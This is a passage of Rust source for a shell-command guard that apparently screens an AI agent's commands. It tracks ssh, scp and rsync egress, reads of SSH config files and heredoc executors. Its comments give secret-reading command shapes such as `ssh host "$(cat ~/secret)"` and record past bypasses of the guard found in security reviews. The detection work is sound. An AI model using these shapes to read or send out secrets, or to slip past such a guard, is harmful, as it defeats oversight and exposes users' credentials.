                    result.push(std::mem::take(&mut current));
                }
            }
            Token::InRedirect => {
                // The operand is the next Word; record its index in the segment.
                if matches!(tokens.get(i + 1), Some(Token::Word(_))) {
                    current.input_redirects.insert(current.words.len());
                    i += 1;
                    if let Token::Word(word) = &tokens[i] {
                        current.words.push(word.clone());
                    }
                }
            }
            Token::OutRedirect => {
                // Consume the target so it is never read as a command operand — but RECORD it:
                // the shell opens `> file` LOCALLY before the command runs, so it must stay in the
                // local half (#575 shape 2, security delta review of #609).
                if let Some(Token::Word(word)) = tokens.get(i + 1) {
                    current.output_redirects.push(word.clone());
                    i += 1;
                }
            }
        }
        i += 1;
    }
    if !current.words.is_empty() || !current.output_redirects.is_empty() {
        result.push(current);
    }
    result
}

/// A heredoc lifted out of a command before tokenizing: its body, and whether that body is a
/// command (fed to an executor) rather than data.
pub struct Heredoc {
    /// The body text, one line per newline, without the terminator line.
    pub body: String,
    /// Whether the body is fed to a program that EXECUTES it, so the body is still a command.
    pub executed: bool,
}

/// Remove heredoc bodies from `command`, returning the remaining command text, each body with its
/// disposition, and whether a heredoc ran to the end of the command unterminated.
///
/// The `<<DELIM` operator goes too — the body is handled here — and a terminated heredoc leaves a
/// NEWLINE in its place, so what followed it stays a segment of its own rather than gluing onto the
/// heredoc's own line. Quoted regions are skipped, so a `<<` inside a string literal is not taken
/// for an operator.
///
/// `unterminated` matters to a caller with its own line parsing: an unterminated body has no
/// knowable end (and `$((1<<3))`, where `<<` is arithmetic, reads `3))` as a delimiter), so such a
/// caller can fall back to a split that follows no heredoc at all rather than eat what follows.
pub fn split_heredocs(command: &str) -> (String, Vec<Heredoc>, bool) {
    let mut kept = String::new();
    let mut bodies: Vec<Heredoc> = Vec::new();
    let mut unterminated = false;
    let mut quote: Option<char> = None;
    let mut chars = command.chars().peekable();

    while let Some(c) = chars.next() {
        if let Some(open) = quote {
            kept.push(c);
            if open == '"' && c == '\\' {
                if let Some(next) = chars.next() {
                    kept.push(next);
                }
            } else if c == open {
                quote = None;
            }
            continue;
        }
        match c {
            '\'' | '"' => {
                quote = Some(c);
                kept.push(c);
            }
            '\\' => {
                kept.push(c);
                if let Some(next) = chars.next() {
                    kept.push(next);
                }
            }
            '<' if chars.peek() == Some(&'<') => {
                chars.next();
                // `<<-` strips leading TABS from the body and from its terminator.
                let tabs = if chars.peek() == Some(&'-') {
                    chars.next();
                    true
                } else {
                    false
                };
                while matches!(chars.peek(), Some(' ') | Some('\t')) {
                    chars.next();
                }
                let mut delim = String::new();
                let mut delim_quote: Option<char> = None;
                while let Some(&c) = chars.peek() {
                    if let Some(open) = delim_quote {
                        chars.next();
                        if c == open {
                            delim_quote = None;
                        } else {
                            delim.push(c);
                        }
                        continue;
                    }
                    match c {
                        '\'' | '"' => {
                            delim_quote = Some(c);
                            chars.next();
                        }
                        // The delimiter ends at a blank or at the END OF THE LINE: without
                        // `\n` here the scan runs on into the heredoc body and swallows it.
                        ' ' | '\t' | '\r' | '\n' | ';' | '|' | '&' | '>' | '<' => break,
                        _ => {
                            delim.push(c);
                            chars.next();
                        }
                    }
                }
                // A bare `<<` (and the `<<<` here-string) is not a heredoc: hand it to the
                // tokenizer.
                if delim.is_empty() {
                    kept.push_str("<<");
                    continue;
                }
                // Words after the delimiter on the same line are still command text.
                while let Some(&c) = chars.peek() {
                    if c == '\n' {
                        break;
                    }
                    kept.push(c);
                    chars.next();
                }
                let executed = heads_an_executor(&kept);
                let mut body = String::new();
                if chars.peek() == Some(&'\n') {
                    chars.next();
                    loop {
                        let mut line = String::new();
                        let mut closed = false;
                        loop {
                            match chars.next() {
                                Some('\n') | None => break,
                                Some(ch) => line.push(ch),
                            }
                        }
                        let candidate = if tabs {
                            line.trim_start_matches('\t')
                        } else {
                            line.as_str()
                        };
                        if candidate == delim {
                            closed = true;
                        } else {
                            body.push_str(candidate);
                            body.push('\n');
                        }
                        if closed {
                            // The terminator's own newline went with the line, and the newline of
                            // the delimiter's line went above: stand one in so what FOLLOWS the
                            // heredoc is a segment of its own and does not glue onto the command
                            // that declared it.
                            kept.push('\n');
                            break;
                        }
                        // An unterminated heredoc runs to the end of the command.
                        if chars.peek().is_none() {
                            unterminated = true;
                            break;
                        }
                    }
                }
                bodies.push(Heredoc { body, executed });
            }
            _ => kept.push(c),
        }
    }
    (kept, bodies, unterminated)
}

/// Whether the segment currently open in `kept` hands its heredoc to a program that EXECUTES it.
fn heads_an_executor(kept: &str) -> bool {
    let tail = kept
        .rsplit(['\n', ';', '|', '&'])
        .next()
        .unwrap_or_default();
    let tokens = tokenize(tail);
    let segs = segments(&tokens);
    let Some(segment) = segs.last() else {
        return false;
    };
    let Some(index) = command_index(&segment.words) else {
        return false;
    };
    let program = basename(&segment.words[index]);
    SHELLS.contains(&program) || HEREDOC_EXECUTORS.contains(&program)
}

/// The index of the command word: skips `VAR=value` assignments and transparent wrappers (and
/// the options/operands those wrappers consume) until the actual command.
fn command_index(words: &[String]) -> Option<usize> {
    let mut i = 0;
    while i < words.len() {
        let word = &words[i];
        if is_assignment(word) {
            i += 1;
            continue;
        }
        let base = basename(word);
        if WRAPPERS.contains(&base) {
            i += 1;
            i = skip_wrapper_args(words, i, base);
            continue;
        }
        return Some(i);
    }
    None
}

/// Skip a wrapper's own options/operands, returning the index of the wrapped command.
fn skip_wrapper_args(words: &[String], mut i: usize, wrapper: &str) -> usize {
    // Options that consume the next word, per wrapper.
    let takes_value: &[&str] = match wrapper {
        "env" => &["-u", "-C", "-S", "--unset", "--chdir", "--split-string"],
        "timeout" => &["-s", "-k", "--signal", "--kill-after"],
        "sudo" | "doas" => &["-u", "-g", "-p", "-C", "-h", "-r", "-t", "-U"],
        _ => &[],
    };
    let mut duration_skipped = false;
    while i < words.len() {
        let word = &words[i];
        if is_assignment(word) {
            i += 1;
            continue;
        }
        if word.starts_with('-') {
            if takes_value.contains(&word.as_str()) {
                i += 2;
            } else {
                i += 1;
            }
            continue;
        }
        if wrapper == "timeout" && !duration_skipped {
            // The first operand is the duration, not the command.
            duration_skipped = true;
            i += 1;
            continue;
        }
        break;
    }
    i
}

/// Whether `token` is a leading `NAME=value` shell assignment.
fn is_assignment(token: &str) -> bool {
    match token.split_once('=') {
        Some((name, _)) => {
            !name.is_empty()
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                && !name.starts_with(|c: char| c.is_ascii_digit())
        }
        None => false,
    }
}

/// The final path component of `word` (the program name).
fn basename(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

/// Whether `path` names an SSH configuration file/directory (see the module docs).
fn names_ssh_config(path: &str) -> bool {
    let expanded = expand_home(path);
    let components: Vec<&str> = expanded
        .split(['/', '\\'])
        .filter(|component| !component.is_empty())
        .collect();
    let Some(ssh_index) = components.iter().rposition(|c| *c == ".ssh") else {
        return false;
    };
    // Reading the `.ssh` directory itself enumerates the config's neighbours; refuse it too.
    if ssh_index + 1 == components.len() {
        return true;
    }
    components[ssh_index + 1..]
        .iter()
        .any(|component| component.to_ascii_lowercase().contains("config"))
}

/// Textually expand `~` and `$HOME`/`${HOME}` to a single `~` so one path shape is judged. No
/// process environment is read: the guard must not depend on the lane's `HOME` when the model
/// can spell the same path several ways.
fn expand_home(path: &str) -> String {
    let path = path
        .replace("${HOME}", "~")
        .replace("$HOME", "~")
        .trim()
        .trim_end_matches([')', ';', ','])
        .to_string();
    path
}

/// Bodies of `$(...)` and backtick command substitutions, so nested egress is inspected.
fn substitution_bodies(command: &str) -> Vec<String> {
    let mut bodies = Vec::new();
    let chars: Vec<char> = command.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        if chars[i] == '$' && chars.get(i + 1) == Some(&'(') {
            let mut depth = 1;
            let start = i + 2;
            let mut j = start;
            while j < chars.len() && depth > 0 {
                if chars[j] == '(' {
                    depth += 1;
                } else if chars[j] == ')' {
                    depth -= 1;
                }
                j += 1;
            }
            if depth == 0 && j > start {
                bodies.push(chars[start..j - 1].iter().collect());
            }
            i = j;
            continue;
        }
        if chars[i] == '`' {
            let start = i + 1;
            if let Some(end) = chars[start..].iter().position(|c| *c == '`') {
                bodies.push(chars[start..start + end].iter().collect());
                i = start + end + 1;
                continue;
            }
        }
        i += 1;
    }
    bodies
}

/// The inline script of a shell invocation (`bash -c '...'`, `sh -lc '...'`), if any.
fn inline_script(args: &[String]) -> Option<String> {
    let mut i = 0;
    while i < args.len() {
        let arg = &args[i];
        if arg.starts_with('-') && !arg.starts_with("--") && arg.contains('c') {
            // `-c script` or `-lc script`: the script is the next word.
            return args.get(i + 1).cloned();
        }
        i += 1;
    }
    None
}

/// The destination shape an `ssh`/`sftp` invocation resolves to.
enum Destination {
    /// A host to check.
    Host(String),
    /// A version/help/query invocation that never connects.
    NoneConnects,
    /// No destination could be proven.
    Ambiguous,
}

/// Parse an `ssh`/`sftp` argument list down to its destination.
fn ssh_destination(args: &[String]) -> Destination {
    let mut harmless = false;
    let mut i = 0;
    while i < args.len() {
        let arg = &args[i];
        if arg == "--" {
            return match args.get(i + 1) {
                Some(dest) => destination_of(dest),
                None => Destination::Ambiguous,
            };
        }
        if arg.starts_with("--") {
            i += 1;
            continue;
        }
        if arg.starts_with('-') && arg.len() > 1 {
            let mut consumed_next = false;
            for (j, c) in arg[1..].chars().enumerate() {
                // Version / help / config-dump / cipher-query: no connection is made.
                if matches!(c, 'V' | 'h' | 'G' | 'Q') {
                    harmless = true;
                }
                if SSH_OPTS_WITH_ARG.contains(&c) {
                    // An attached value stays in the token; otherwise the next word is the value.
                    if j + 1 == arg[1..].chars().count() {
                        consumed_next = true;
                    }
                    break;
                }
            }
            i += if consumed_next { 2 } else { 1 };
            continue;
        }
        return destination_of(arg);
    }
    if harmless {
        Destination::NoneConnects
    } else {
        Destination::Ambiguous
    }
}
/// The byte RANGES of `command` holding a REMOTE operand of `ssh`/`sftp`/`scp`/`rsync`.
///
/// `ssh` runs everything after its destination on the REMOTE host, so a path those words carry
/// (`ssh example-host 'ls ~/work/x'`) is not a path on this machine: not against the local `$HOME`,
/// and its `~` is the remote user's home. `scp`/`rsync` name such a path in every `[user@]host:path`
/// operand, on either side of the copy.
///
/// The answer is BYTE RANGES into `command`, not text (#876). Spelling cannot carry the
/// distinction: [`tokenize`] strips quote context and stitches `'~/sec'ret` into one word while the
/// caller splits on the quote, and a `scp` operand (`host:path`) has no local counterpart at all. A
/// range says where a word CAME FROM, so the caller skips by provenance — the #575 shape 2 rule
/// without the spelling comparison — and a path spelled once remotely and used again locally is
/// outside the range and stays under the guard.
///
/// Everything that is not a remote operand is local, and so is anything the shell opens before the
/// command starts: an input redirect (`ssh host 'true' < ~/secret`) and an output redirect
/// (`ssh host 'cat ~/secret' > ~/secret`) are opened LOCALLY (security re-review of #609). So is
/// every word of a LOOPBACK destination — `ssh localhost 'cat ~/secret'` runs its "remote" command
/// on this machine.
///
/// A command substitution expands LOCALLY (`ssh host "$(cat ~/secret)"` reads this machine's file),
/// so a word carrying one is not ranged — unless it sits inside single-quoted remote text, where
/// the REMOTE shell does the expansion (`ssh host 'echo $(cat ~/secret)'`). A process substitution
/// is expanded locally whatever the quoting and its `<(`/`>(` half does not survive the split as
/// one word, so a line carrying one ranges nothing (as in #609).
pub(crate) fn ssh_remote_ranges(command: &str) -> Vec<std::ops::Range<usize>> {
    if command.contains("<(") || command.contains(">(") {
        return Vec::new();
    }
    let mut ranges = Vec::new();
    let (segments, _) = span_segments(command);
    for segment in segments {
        let words: Vec<String> = segment.words.iter().map(|word| word.text.clone()).collect();
        let Some(index) = command_index(&words) else {
            continue;
        };
        match basename(&words[index]) {
            "ssh" | "sftp" => ssh_remote_after_destination(&segment, index, &mut ranges),
            "scp" | "rsync" => copy_remote_operands(&words[index], &segment, index, &mut ranges),
            _ => {}
        }
    }
    ranges
}

/// One word of a command: its text with the quotes stripped (exactly as [`tokenize`] strips them),
/// the byte range it occupies in the raw command, and how it was written.
struct WordSpan {
    text: String,
    start: usize,
    end: usize,
    /// The word carries a `$`/`` ` `` that the LOCAL shell would expand, i.e. one OUTSIDE single
    /// quotes. Decided per CHARACTER, not per word: a mixed word (`~/"$X"`) expands locally, while
    /// `'echo $(cat ~/x)'` is expanded by the remote shell and is rangeable.
    local_expansion: bool,
    /// The word is a redirect target, which the shell opens LOCALLY.
    local: bool,
}

/// One command segment as [`WordSpan`]s.
#[derive(Default)]
struct SpanSegment {
    words: Vec<WordSpan>,
    /// The word now being read is a redirect target and takes its `local` flag.
    pending_local: bool,
    /// How this segment is separated from the one before it (#876 token judge).
    sep: Option<SepKind>,
}

/// One word of a shell line as the token judge sees it (#876): the literal text after quote
/// removal, and whether it carries an expansion the local shell performs.
pub(crate) struct JudgeWord {
    pub(crate) text: String,
    pub(crate) start: usize,
    pub(crate) end: usize,
    /// The word carries a `$`/`` ` `` OUTSIDE single quotes, so its value is not literal.
    pub(crate) expanded: bool,
    /// The word is a redirect target (`< x`, `> x`, `&> x`), never a command operand.
    pub(crate) redirect: bool,
}

/// One command segment as the token judge sees it.
pub(crate) struct JudgeSegment {
    pub(crate) words: Vec<JudgeWord>,
    /// How this segment was separated from the previous one; `None` for the first.
    pub(crate) sep: Option<SepKind>,
}

/// Split `command` for the token judge (#876): segments in line order, each with its separator and
/// its words as literals.
///
/// This is [`span_segments`] plus the one fact the judge needs and no other caller does — the
/// separator KIND. `None` means the judge cannot answer and the caller keeps main's rule.
///
/// A line carrying a heredoc answers `None`, for two reasons. The body is lifted out before
/// splitting, so the offsets would no longer line up with the raw line the caller tokenises; and
/// the `<<EOF` is consumed with the body, so the judge never sees a delimiter as an operand at all.
/// Marking the last surviving word as the delimiter was wrong — in `cat <<EOF | tee out.txt` that
/// word is `out.txt`, a real operand — and no field is needed once heredocs are not judged.
/// So is an UNTERMINATED heredoc: its body has no knowable end (`$((1<<3))` reads `3))` as a
/// delimiter) and the same fallback keeps every line after it from being eaten.
/// An unterminated QUOTE also answers `None`, as [`span_segments`] does.
pub(crate) fn judge_segments(command: &str) -> Option<Vec<JudgeSegment>> {
    let (kept, heredocs, unterminated) = split_heredocs(command);
    if unterminated || !heredocs.is_empty() {
        return None;
    }
    let (spans, complete) = span_segments(&kept);
    if !complete {
        return None;
    }
    Some(
        spans
            .into_iter()
            .map(|span| JudgeSegment {
                words: span
                    .words
                    .into_iter()
                    .map(|word| JudgeWord {
                        text: word.text,
                        start: word.start,
                        end: word.end,
                        expanded: word.local_expansion,
                        redirect: word.local,
                    })
                    .collect(),
                sep: span.sep,
            })
            .collect(),
    )
}

/// Split `command` into segments of [`WordSpan`]s.
///
/// The quoting, separator and redirect rules are [`tokenize`]'s and [`segments`]'s restated with
/// byte offsets, because the ranges must agree with the caller's tokens word for word and neither
/// [`Token`] nor [`Segment`] carries a position. [`tokenize`] itself is left alone: every other
/// caller wants the words only.
fn span_segments(command: &str) -> (Vec<SpanSegment>, bool) {
    let mut segments: Vec<SpanSegment> = Vec::new();
    let mut current = SpanSegment::default();
    let mut word = String::new();
    let mut start: Option<usize> = None;
    let mut end = 0;
    let mut local_expansion = false;
    let mut quote: Option<char> = None;
    let mut chars = command.char_indices().peekable();
    while let Some((index, c)) = chars.next() {
        end = index + c.len_utf8();
        if let Some(open) = quote {
            start.get_or_insert(index);
            if open == '\'' {
                if c == '\'' {
                    quote = None;
                } else {
                    word.push(c);
                }
                continue;
            }
            match c {
                '\\' => {
                    if let Some((next_index, next)) = chars.next() {
                        word.push(next);
                        end = next_index + next.len_utf8();
                    }
                }
                '"' => quote = None,
                _ => {
                    local_expansion |= matches!(c, '$' | '`');
                    word.push(c);
                }
            }
            continue;
        }
        match c {
            '\'' | '"' => {
                start.get_or_insert(index);
                quote = Some(c);
            }
            '\\' => {
                start.get_or_insert(index);
                if let Some((next_index, next)) = chars.next() {
                    // `\` before a newline is a LINE CONTINUATION: the shell joins the two halves
                    // into one word (`c\<newline>d /home/u` is `cd /home/u`), so the newline is
                    // consumed and NOT put in the word. Pushed, `cd` broke into `c\` and `d`, the
                    // command word was never seen, and the `cd` went unjudged.
                    if next != '\n' {
                        word.push(next);
                    }
                    end = next_index + next.len_utf8();
                }
            }
            ' ' | '\t' | '\r' => {
                flush_span(
                    &mut current,
                    &mut word,
                    &mut start,
                    end,
                    &mut local_expansion,
                );
            }
            '\n' | ';' | '|' => {
                flush_span(
                    &mut current,
                    &mut word,
                    &mut start,
                    end,
                    &mut local_expansion,
                );
                if !current.words.is_empty() {
                    segments.push(std::mem::take(&mut current));
                    // #876: the kind is attached to the segment it introduces, which is the fresh
                    // `current` — so it is written once and never carried across iterations.
                    current.sep = Some(match c {
                        '\n' | ';' => SepKind::Sequence,
                        _ => {
                            if chars.peek().map(|(_, c)| *c) == Some('|') {
                                chars.next();
                                SepKind::Alternative
                            } else {
                                SepKind::Pipeline
                            }
                        }
                    });
                    current.pending_local = false;
                }
            }
            '&' => {
                flush_span(
                    &mut current,
                    &mut word,
                    &mut start,
                    end,
                    &mut local_expansion,
                );
                // #876: an `&` belonging to a REDIRECT is not a separator. `&>f` and `&>>f` send
                // both streams to a LOCAL file, so the word after them is a redirect target and
                // the segment carries on — taken as a lone `&` it read as a BACKGROUND on the spot
                // and split the command in the middle of the operator.
                if chars.peek().map(|(_, c)| *c) == Some('>') {
                    chars.next();
                    if chars.peek().map(|(_, c)| *c) == Some('>') {
                        chars.next();
                    }
                    // #623/#876: zsh's clobber spellings take the same suffix as the plain
                    // redirects above — `&>!` and `&>|` are operators too, and the `!` left
                    // standing reads as a word.
                    if matches!(chars.peek().map(|(_, c)| *c), Some('!') | Some('|')) {
                        chars.next();
                    }
                    current.pending_local = true;
                    continue;
                }
                if !current.words.is_empty() {
                    segments.push(std::mem::take(&mut current));
                    current.sep = Some(if chars.peek().map(|(_, c)| *c) == Some('&') {
                        chars.next();
                        SepKind::Sequence
                    } else {
                        SepKind::Background
                    });
                    current.pending_local = false;
                }
            }
            '<' => {
                strip_span_fd(&mut word, &mut start);
                flush_span(
                    &mut current,
                    &mut word,
                    &mut start,
                    end,
                    &mut local_expansion,
                );
                current.pending_local = true;
            }
            '>' => {
                strip_span_fd(&mut word, &mut start);
                flush_span(
                    &mut current,
                    &mut word,
                    &mut start,
                    end,
                    &mut local_expansion,
                );
                if chars.peek().map(|(_, c)| *c) == Some('>') {
                    chars.next();
                }
                // #623: the zsh clobber spellings are operators, never words.
                if matches!(chars.peek().map(|(_, c)| *c), Some('!') | Some('|')) {
                    chars.next();
                }
                // #876: descriptor duplication — `2>&1`, `>&2`, `2>&-`. The `&` here belongs to
                // the redirect, so the segment must NOT end on it; the target (`1`, `2`) is a file
                // descriptor and not a word either. Without this, `grep x f 2>&1 | tail` split at
                // the `&` into a BACKGROUND segment and the judge refused the line for a
                // background the shell never had.
                if chars.peek().map(|(_, c)| *c) == Some('&') {
                    chars.next();
                    while chars
                        .peek()
                        .is_some_and(|(_, c)| c.is_ascii_alphanumeric() || *c == '-')
                    {
                        chars.next();
                    }
                    // #623/#876: zsh spells the clobber form of this operator `&>!` (and `>&!`), so
                    // the suffix belongs to the operator and the target that follows is still a
                    // LOCAL file. Left standing, the `!` became a word of its own and the target was
                    // judged remote.
                    if matches!(chars.peek().map(|(_, c)| *c), Some('!') | Some('|')) {
                        chars.next();
                    }
                    current.pending_local = true;
                    continue;
                }
                current.pending_local = true;
            }
            _ => {
                start.get_or_insert(index);
                local_expansion |= matches!(c, '$' | '`');
                word.push(c);
            }
        }
    }
    flush_span(
        &mut current,
        &mut word,
        &mut start,
        end,
        &mut local_expansion,
    );
    if !current.words.is_empty() {
        segments.push(current);
    }
    // An unterminated quote means the split is untrustworthy, so the caller that needs the words as
    // OPERANDS is told; the caller that only needs the remote RANGES still takes what was split. The
    // second value carries that fact rather than the whole `Option`: a truncated line (a census row
    // ending `…`) used to lose `span_segments` entirely, and with it EVERY remote range, so the whole
    // remote payload was judged as local paths — the #876 regression.
    let complete = quote.is_none();
    (segments, complete)
}

fn flush_span(
    segment: &mut SpanSegment,
    word: &mut String,
    start: &mut Option<usize>,
    end: usize,
    local_expansion: &mut bool,
) {
    let flag = std::mem::take(local_expansion);
    let Some(begin) = start.take() else {
        return;
    };
    if word.is_empty() {
        return;
    }
    segment.words.push(WordSpan {
        text: std::mem::take(word),
        start: begin,
        end,
        local_expansion: flag,
        local: std::mem::take(&mut segment.pending_local),
    });
}

/// [`strip_fd_number`] with the span bookkeeping ([`tokenize`]'s fd handling).
fn strip_span_fd(word: &mut String, start: &mut Option<usize>) {
    if start.is_some() && !word.is_empty() && word.chars().all(|c| c.is_ascii_digit()) {
        word.clear();
        *start = None;
    }
}

/// Whether a copy operand is a LOCAL path, decided by SYNTAX alone.
///
/// A word is remote only if its prefix actually looks like a host, so this is the test for the
/// other side. It must not consult the filesystem: a copy DESTINATION usually does not exist yet,
/// so `nothere:notes` would otherwise be read as remote precisely because nothing is there, and the
/// destination is the whole reason both sides of a copy are walked.
///
/// A prefix is a host when it carries `@` (`user@host:path`) or a `.` (`build.example:path`), or
/// when the part after the colon is a path (`build:/srv/x`). A bare dotless word with a bare
/// slashless tail (`nothere:notes`) is a local file name with a colon in it.
fn is_local_operand(text: &str) -> bool {
    if text.starts_with('/') || text.starts_with("./") || text.starts_with('~') {
        return true;
    }
    let Some(colon) = text.find(':') else {
        return true;
    };
    let (prefix, tail) = (&text[..colon], &text[(colon + 1)..]);
    if prefix.contains('/') || prefix.contains('@') || prefix.contains('.') {
        return false;
    }
    !tail.starts_with(['/', '~', '.'])
}

/// Whether a host is this machine. A loopback destination runs its command HERE, so its "remote"
/// paths are local paths and stay under the guard.
fn is_loopback_host(host: &str) -> bool {
    let host = normalize_host(host);
    LOOPBACK_HOSTS
        .iter()
        .any(|loop_host| normalize_host(loop_host) == host)
}

/// Whether an `ssh` option word consumes the FOLLOWING word as its value.
///
/// A value ATTACHED to its flag (`-p2222`, `-oK=v`, `--opt=value`) stays in the word and consumes
/// nothing, so the destination after it is still the destination. A group of bundled flags
/// (`-ti`) consumes the next word only if its LAST flag takes an argument — `-ti /key host` has
/// `i` last, so `/key` is its value and `host` is still the destination, while `-it /key host` has
/// `t` last, so nothing is consumed and the key really is the host. A spaced `-o VALUE` consumes
/// the next word.
/// Whether an option word consumes the FOLLOWING word as its value.
///
/// **One rule for every walk** (#890 F5). It is [`ssh_destination`]'s shape, taken from there
/// deliberately: walk a group's characters and, at the FIRST flag that takes a value, consume the
/// next word only if that flag is the group's LAST character. A value ATTACHED to its flag
/// (`-i/path.pem`, `-Jbastion`, `-p2222`, `-oK=v`) is therefore never consumed, whatever character
/// its value happens to end with — keying on the value's last character is what ate the destination
/// in F4, F5 and F6, and un-guarded the remote command behind it.
///
/// Two rules disagreeing was the root bug: the destination and the ranged command were computed by
/// different functions, so any spelling they read differently produced exactly that hole.
fn option_takes_next_word(flags: &str, value_flags: &[char]) -> bool {
    // A long option still waiting for its value (`--opt VALUE`); `--opt=value` carries it inline.
    if flags.starts_with('-') {
        return !flags.contains('=');
    }
    let mut rest = flags.chars();
    while let Some(c) = rest.next() {
        if value_flags.contains(&c) {
            // Consumes the next word only when it is the group's last flag (`-ti VALUE`); an
            // attached value (`-ikey.pem`) already carries one.
            return rest.next().is_none();
        }
    }
    false
}

/// Whether a bundled `ssh`/`sftp` option group consumes the next word.
fn ssh_option_takes_next_word(flags: &str) -> bool {
    option_takes_next_word(flags, SSH_OPTS_WITH_ARG)
}

/// Range the remote command of an `ssh`/`sftp` segment: every word after the destination.
fn ssh_remote_after_destination(
    segment: &SpanSegment,
    index: usize,
    ranges: &mut Vec<std::ops::Range<usize>>,
) {
    let mut position = index + 1;
    while let Some(word) = segment.words.get(position) {
        if word.local {
            position += 1;
            continue;
        }
        if word.text == "--" {
            position += 1;
            continue;
        }
        // An option is local, but the value it consumes must not be read as the destination
        // (`-i /home/u/key`). Skipped exactly as [`ssh_destination`] skips them.
        if let Some(flags) = word.text.strip_prefix('-') {
            position += if ssh_option_takes_next_word(flags) {
                2
            } else {
                1
            };
            continue;
        }
        // The destination word is local. A LOOPBACK destination ends the remote command: it runs on
        // this machine, so every path after it stays under the guard.
        position += 1;
        if extract_host(&word.text).is_some_and(|host| is_loopback_host(&host)) {
            return;
        }
        for word in &segment.words[position..] {
            if !word.local {
                push_remote(word, ranges);
            }
        }
        return;
    }
}

/// Range the `[user@]host:path` operands of an `scp`/`rsync` segment, on either side of the copy.
fn copy_remote_operands(
    program: &str,
    segment: &SpanSegment,
    index: usize,
    ranges: &mut Vec<std::ops::Range<usize>>,
) {
    let mut position = index + 1;
    while let Some(word) = segment.words.get(position) {
        if word.text == "--" {
            position += 1;
            continue;
        }
        if word.text.starts_with('-') && word.text.len() > 1 {
            // `-i key` / `--rsh=cmd`: the value must not be read as an operand.
            position += if copy_option_takes_value(program, &word.text) {
                2
            } else {
                1
            };
            continue;
        }
        // Each operand is judged ON ITS OWN: a copy has at most one remote side, so the other side
        // is local whatever it looks like, and judging by position after the first remote word
        // lets the local destination (`src: /tmp/local`) escape the guard entirely.
        //
        // #890 F7: A1's bare-colon relaxation (`nothere:notes` is a local file name) holds for the
        // DESTINATION only. As a SOURCE, `host:path` with a bare path is the ordinary remote form —
        // `scp build:notes /tmp/y` means "fetch `~/notes` off `build`" — so applying it to sources
        // loses the source entirely. The destination is the last operand.
        let is_destination = !has_later_operand(program, &segment.words, position);
        if let Some(host) = remote_host_of_spec(&word.text) {
            // A LOOPBACK target runs on this machine (`scp localhost:/x /tmp/y`), exactly as a
            // loopback `ssh` destination does, so its path is a LOCAL path.
            let local_name = is_destination && is_local_operand(&word.text);
            if !is_loopback_host(&host) && !local_name {
                push_remote(word, ranges);
            }
        }
        position += 1;
    }
}

/// Whether a non-option OPERAND follows `position`, skipping options and the values they consume.
///
/// #890 L2: "no later word that is not an option" counted an option's VALUE as an operand, so a
/// trailing option after the destination (`scp a:/x b:notes -o Foo`) made the destination read as a
/// SOURCE and ranged a local path. An option is skipped together with the value it consumes, and
/// the shared [`copy_option_takes_value`] rule keeps "consumes" agreeing with the operand walk
/// above — one rule, the same one that decides whether a word after an option is a value.
///
/// #907 M1: that VALUE SKIP is `rsync`, which permutes — real `scp` stops option parsing at the
/// first operand, so a trailing `-o Foo` after the destination is itself an OPERAND and the word
/// before it is still a SOURCE. So for `scp` a later word of ANY shape proves a later operand and
/// nothing is skipped: skipping `-o`'s value there ran past the real source and dropped its host
/// from the ranges (`scp build:/x build2:notes -o Foo` ranged only `build:/x`). Measured on
/// OpenSSH_8.9p1 versus rsync 3.2.7: `scp f1 abs4 --max-size 1000000` never creates `abs4`, every
/// rsync spelling creates its destination.
///
/// #907 M2: after `--` a word is an operand whatever it starts with, for BOTH programs, so the
/// test below must not happen at all — the old `continue` on `--` walked straight back into it and
/// skipped a dash-named destination (`scp build:notes -- -dir` ranged nothing).
fn has_later_operand(program: &str, words: &[WordSpan], position: usize) -> bool {
    // `scp` stops parsing here: the first later word is an operand already.
    let stops_at_operand = program == "scp";
    let mut later = position + 1;
    while let Some(word) = words.get(later) {
        if word.text == "--" {
            // The next word, if any, is an operand however it is spelled.
            return words.get(later + 1).is_some();
        }
        if stops_at_operand {
            return true;
        }
        if word.text.starts_with('-') && word.text.len() > 1 {
            later += if copy_option_takes_value(program, &word.text) {
                2
            } else {
                1
            };
            continue;
        }
        return true;
    }
    false
}

/// Range one remote word, unless a substitution in it is expanded LOCALLY.
fn push_remote(word: &WordSpan, ranges: &mut Vec<std::ops::Range<usize>>) {
    // Inside single-quoted remote text the REMOTE shell does the expansion for us
    // (`ssh host 'echo $(cat ~/x)'`); anywhere else the local shell reads this machine's file.
    if !word.local_expansion {
        ranges.push(word.start..word.end);
    }
}

/// The host of an `ssh -W host:port` direct connection, if one is present.
fn ssh_forward_host(args: &[String]) -> Option<String> {
    let mut i = 0;
    while i < args.len() {
        let arg = &args[i];
        if arg == "-W" {
            return args.get(i + 1).and_then(|value| extract_host(value));
        }
        if let Some(value) = arg.strip_prefix("-W") {
            if !value.is_empty() {
                return extract_host(value);
            }
        }
        i += 1;
    }
    None
}

/// Every jump host an `ssh`/`sftp`/`scp` invocation names: `-J a[,b]` and
/// `-o ProxyJump=a[,b]`. Each link is egress to that host, independent of the login
/// destination, so each is checked like a destination. `ProxyJump=none` is the documented way to
/// disable jumping and is not a host.
fn jump_hosts(args: &[String]) -> Vec<String> {
    let mut hosts = Vec::new();
    let mut i = 0;
    while i < args.len() {
        let arg = &args[i];
        let value = if arg == "-J" || arg == "-o" {
            let next = args.get(i + 1).map(String::as_str);
            i += 2;
            if arg == "-J" {
                next
            } else {
                next.and_then(proxy_jump_value)
            }
        } else if let Some(attached) = arg.strip_prefix("-J") {
            i += 1;
            (!attached.is_empty()).then_some(attached)
        } else if let Some(attached) = arg.strip_prefix("-o") {
            i += 1;
            proxy_jump_value(attached)
        } else {
            i += 1;
            continue;
        };
        if let Some(value) = value {
            for part in value.split(',') {
                let part = part.trim();
                if part.eq_ignore_ascii_case("none") {
                    continue;
                }
                if let Some(host) = extract_host(part) {
                    hosts.push(host);
                }
            }
        }
    }
    hosts
}

/// The value of a `ProxyJump=<hosts>` option, if `option` is one.
fn proxy_jump_value(option: &str) -> Option<&str> {
    let (name, value) = option.split_once('=')?;
    name.trim()
        .eq_ignore_ascii_case("ProxyJump")
        .then_some(value.trim())
}

/// Interpret an `ssh` destination operand.
fn destination_of(dest: &str) -> Destination {
    match extract_host(dest) {
        Some(host) => Destination::Host(host),
        None => Destination::Ambiguous,
    }
}

/// The host inside a destination or remote spec. Handles `user@host`, `ssh://user@host:22`,
/// bracketed IPv6, and `host:path`.
fn extract_host(spec: &str) -> Option<String> {
    if let Some(authority) = url_authority(spec) {
        return host_of_authority(authority);
    }
